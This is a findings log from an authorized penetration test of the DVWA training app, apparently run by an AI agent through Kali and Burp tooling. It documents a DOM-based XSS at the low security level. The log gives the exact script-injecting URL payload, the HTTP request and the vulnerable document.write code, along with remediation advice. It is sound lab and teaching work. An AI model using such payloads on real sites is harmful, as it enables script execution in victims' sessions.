# Findings Log — DVWA DOM Based Cross Site Scripting (XSS), Security: Low

- Target: DVWA (XAMPP) at http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_d/
- Scope: owner-authorized lab engagement (owner's own environment)
- Module: DOM Based Cross Site Scripting (XSS)
- DVWA page id: xss_d
- Security level: low
- Date: 2026-08-18
- Methodology: scope -> recon -> enumeration -> vuln analysis -> exploitation -> evidence -> report
- Traffic routing: all HTTP via Burp proxy (host 127.0.0.1:8080, Kali [REDACTED_INTERNAL_IP]:8080)

---

## F-001 — MCP/Burp pre-flight validated for the XSS engagement
- Phase: scope-and-authorization / recon
- Status: confirmed
- Severity: info
- Target/endpoint: Kali MCP server, Burp MCP, Burp proxy listener, DVWA base URL
- Timestamp: 2026-08-18T09:29:31Z
- Description: Pre-flight completed before touching the DVWA XSS modules. Kali API server is reachable and healthy, although it reports all_essential_tools_available=false with dirb/gobuster/nikto/nmap unavailable. Burp MCP is reachable, a fresh canary sent from Kali through the Burp proxy landed in Burp proxy history, and DVWA responded through the proxy at the expected base URL.
- Evidence:
  - Command: mcp__kali__server_health
  - Output: status=healthy; message="Kali Linux Tools API Server is running"; all_essential_tools_available=false; tools_status dirb=false gobuster=false nikto=false nmap=false
  - Command: mcp__burp__get_proxy_http_history(count=1, offset=0)
  - Output: successful response from proxy history API (Burp MCP reachable)
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -o /dev/null -w '%{http_code}' http://example.com/diag-canary-20260818-xss
  - Output: 404
  - Command: mcp__burp__get_proxy_http_history_regex(count=5, offset=0, regex=diag-canary-20260818-xss)
  - Output: request GET /diag-canary-20260818-xss HTTP/1.1 present in Burp history with HTTP/1.1 404 Not Found response
  - Command: mcp__kali__execute_command: curl -m 12 -s -x http://[REDACTED_INTERNAL_IP]:8080 -i http://[REDACTED_INTERNAL_IP]/dvwa/login.php | head -40
  - Output: HTTP/1.1 200 OK from Apache/2.4.58 (Win64) OpenSSL/3.1.3 PHP/8.2.12; title Login :: Damn Vulnerable Web Application (DVWA)
- Impact: establishes auditable proxy coverage and confirms the target is reachable in the expected state before testing.
- Remediation: n/a

## F-002 — DOM XSS via `default` query string in language selector
- Phase: vuln-analysis / exploitation
- Status: confirmed
- Severity: medium
- Target/endpoint: http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_d/
- Timestamp: 2026-08-18T09:29:31Z
- Description: At security level LOW the page reads the `default` value directly from `document.location.href`, decodes it, and writes it into the DOM with `document.write()`. The exact browser URL caused JavaScript execution and changed the page background to red while setting `document.body.dataset.xss` to `low`.
- Evidence:
  - Command: proxied DVWA request/response recorded in [evidence/http-proof.txt](evidence/http-proof.txt)
  - Output: Browser evidence: `document.body.dataset.xss` returned `low` and `getComputedStyle(document.body).backgroundColor` returned `rgb(255, 0, 0)`.
  - Screenshots:

    ![F-002 payload state](evidence/2026-08-18_F-002_payload_form.png)

    ![F-002 result state](evidence/2026-08-18_F-002_result.png)
- Reproduction (step-by-step):
  1. Log in to DVWA as `admin/password`.
  2. Set the security level to `low`.
  3. Open DOM Based Cross Site Scripting (XSS).
  4. Use the exact payload/input below.
  5. Submit the request or load the exact browser URL.
  6. Observe the proving behavior described below.
- Exact successful payload/input:

  ```text
  http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_d/?default=English<script>document.body.style.background='red';document.body.dataset.xss='low'</script>
  ```

Browser URL used
```text
http://[REDACTED_INTERNAL_IP]/dvwa/vulnerabilities/xss_d/?default=English<script>document.body.style.background='red';document.body.dataset.xss='low'</script>
```

HTTP Request
```http
GET /dvwa/vulnerabilities/xss_d/?default=English%3Cscript%3Edocument.body.style.background%3D'red'%3Bdocument.body.dataset.xss%3D'low'%3C%2Fscript%3E HTTP/1.1
Host: [REDACTED_INTERNAL_IP]
Cookie: [authenticated DVWA session; security=low]
```

HTTP Response
```http
HTTP/1.1 200 OK
Content-Type: text/html;charset=utf-8
...

document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
```

- Why this evidence proves the finding: Browser evidence: `document.body.dataset.xss` returned `low` and `getComputedStyle(document.body).backgroundColor` returned `rgb(255, 0, 0)`.
- Vulnerable code:

```php
// xss_d/source/low.php
# No protections, anything goes
```
```php
// xss_d/index.php
if (document.location.href.indexOf("default=") >= 0) {
    var lang = document.location.href.substring(document.location.href.indexOf("default=")+8);
    document.write("<option value='" + lang + "'>" + decodeURI(lang) + "</option>");
}
```
- Why it is vulnerable: The client-side code treats attacker-controlled URL content as HTML and injects it into the page with `document.write()`. No server-side or client-side neutralization prevents script execution.
- File/path reference:
  `D:\xampp\htdocs\dvwa\vulnerabilities\xss_d\source\low.php`; `D:\xampp\htdocs\dvwa\vulnerabilities\xss_d\index.php`
- Impact: Arbitrary JavaScript execution in the application origin. An attacker can modify page content, run same-origin requests, and abuse any non-HttpOnly client-side state available to the victim session.
- Remediation: Perform context-appropriate output encoding on every untrusted value before it reaches the browser; avoid blacklist-based filtering; validate inputs only as a secondary control; and keep dangerous inline script/event-handler sinks out of templates.
